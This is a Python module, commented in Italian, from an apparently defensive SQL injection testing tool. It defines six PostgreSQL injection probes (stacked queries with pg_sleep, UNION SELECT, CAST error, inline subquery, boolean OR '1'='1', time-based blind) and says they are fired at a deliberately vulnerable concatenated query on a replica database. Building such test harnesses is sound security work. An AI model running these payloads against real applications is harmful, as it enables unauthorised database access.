#LIBRERIA DEI PAYLOAD DI SQL INJECTION (RF-09)
#
#Questo file contiene SOLO i dati degli attacchi: per ciascuna delle sei famiglie
#di SQL injection (RF-09) definisce le stringhe da iniettare e il modo in cui si
#riconosce se l'attacco e' andato a buon fine (RF-10). Non tocca il database: chi
#esegue davvero le query e confronta le risposte e' il motore in engine.py.
#
#Tenere i payload separati dal motore ha due vantaggi: si leggono e si correggono
#senza toccare la logica, e in futuro aggiungere un payload a una famiglia non
#richiede di modificare engine.py.
#
#Dialetto: PostgreSQL (l'immagine della replica e' postgres:16-alpine, cfr. config.py).
#Le stringhe qui sotto sono iniettate come "input utente" dentro una query che il
#motore costruisce per concatenazione (volutamente vulnerabile), nella forma:
#
#    SELECT <colonna> FROM <tabella> WHERE <colonna> = '<INPUT>'
#
#dove <INPUT> e' una delle stringhe di questo file. Ogni payload chiude l'apice (')
#e aggiunge codice; il commento finale (--) neutralizza l'apice di chiusura residuo.

from __future__ import annotations

from dataclasses import dataclass

from backend.orchestrator.models import AttackFamily

#----------------------------------------------------------------------
#BLOCCO 1: COSTANTI

#Input "di controllo": una stringa innocua che quasi certamente non corrisponde a
#nessun dato. Serve come termine di paragone (RF-10): il motore esegue prima questa,
#poi il payload, e confronta le due risposte.
CONTROL_INPUT = "twinshell_control_probe"

#Ritardo richiesto dagli attacchi basati sul tempo (time-based e stacked). Il motore
#conferma l'attacco se la risposta tarda almeno TIME_CONFIRM_RATIO volte questo valore
#(il margine assorbe la latenza normale della rete e del database).
TIME_DELAY_SECONDS = 2.0
TIME_CONFIRM_RATIO = 0.75  # soglia di conferma = TIME_DELAY_SECONDS * TIME_CONFIRM_RATIO


#----------------------------------------------------------------------
#BLOCCO 2: STRUTTURA DI UN PROBE
#Un Probe descrive UN tentativo di attacco: a quale famiglia appartiene, con quale
#tecnica si decide se e' confermato e quali input vanno iniettati.
@dataclass(frozen=True)
class Probe:
    """Un singolo tentativo di SQL injection e la regola per confermarlo (RF-10).

    technique indica come engine.py decide la conferma:
      - "boolean": inputs = (vero, falso). Confermato se le due query restituiscono
                   un numero di righe diverso (la clausola WHERE e' manipolabile).
      - "content": inputs = (payload,). Confermato se la query va a buon fine e
                   restituisce un contenuto diverso da quello della query di controllo.
      - "error":   inputs = (payload,). Confermato se il payload provoca un errore del
                   database che la query di controllo non provocava.
      - "time":    inputs = (payload,). Confermato se la risposta tarda oltre la soglia
                   (l'attacco ha fatto eseguire pg_sleep).
    """

    family: AttackFamily
    technique: str
    inputs: tuple[str, ...]
    label: str  # descrizione leggibile, finisce nel dettaglio dell'evento e nei log


#----------------------------------------------------------------------
#BLOCCO 3: COSTRUZIONE DEI PROBE
#I payload che usano il ritardo lo ricevono come parametro, cosi' lo stesso valore
#(TIME_DELAY_SECONDS) compare una sola volta e resta allineato con la soglia di conferma.
def build_probes(delay: float = TIME_DELAY_SECONDS) -> list[Probe]:
    """Restituisce un probe per famiglia, nell'ordine di partenza di RF-09/RF-12.

    L'ordine segue la dichiarazione di AttackFamily: dalla tecnica piu' grave
    (stacked queries) alla meno sfruttabile (time-based blind)."""
    return [
        Probe(
            family=AttackFamily.STACKED_QUERIES,
            technique="time",
            #Statement separato da ';' : se la replica lo esegue (e dorme), vuol dire
            #che accetta query impilate, la forma piu' pericolosa (puo' modificare dati).
            inputs=(f"x'; SELECT pg_sleep({delay:g})--",),
            label="Stacked query: esecuzione di uno statement aggiuntivo",
        ),
        Probe(
            family=AttackFamily.UNION_BASED,
            technique="content",
            #UNION aggiunge una riga che la query originale non avrebbe mai restituito:
            #il contenuto cambia rispetto al controllo.
            inputs=("x' UNION SELECT NULL--",),
            label="Union-based: estrazione diretta tramite UNION SELECT",
        ),
        Probe(
            family=AttackFamily.ERROR_BASED,
            technique="error",
            #Il CAST di un testo non numerico a intero provoca un errore del database:
            #un messaggio d'errore dove il controllo rispondeva normalmente conferma
            #che l'input raggiunge il motore SQL.
            inputs=("x' AND 1=CAST('twinshell' AS integer)--",),
            label="Error-based: errore del database provocato dal payload",
        ),
        Probe(
            family=AttackFamily.INLINE_QUERIES,
            technique="content",
            #Sotto-query inline: se la WHERE diventa vera grazie alla sotto-query,
            #vengono restituite righe che il controllo non restituiva.
            inputs=("x' OR 1=(SELECT 1)--",),
            label="Inline query: sotto-query nella clausola WHERE",
        ),
        Probe(
            family=AttackFamily.BOOLEAN_BLIND,
            technique="boolean",
            #Coppia vero/falso: se la condizione sempre vera restituisce righe diverse
            #dalla condizione sempre falsa, l'attaccante controlla la logica della query.
            inputs=("x' OR '1'='1", "x' OR '1'='2"),
            label="Boolean-based blind: condizione vera contro condizione falsa",
        ),
        Probe(
            family=AttackFamily.TIME_BLIND,
            technique="time",
            #pg_sleep dentro una sotto-query: niente dati visibili, ma il ritardo della
            #risposta rivela che il payload e' stato eseguito.
            inputs=(f"x' OR 1=(SELECT 1 FROM pg_sleep({delay:g}))--",),
            label="Time-based blind: ritardo della risposta tramite pg_sleep",
        ),
    ]


#Ordine di partenza delle famiglie (RF-09): e' l'ordine di dichiarazione dell'enum.
DEFAULT_ORDER: tuple[AttackFamily, ...] = tuple(AttackFamily)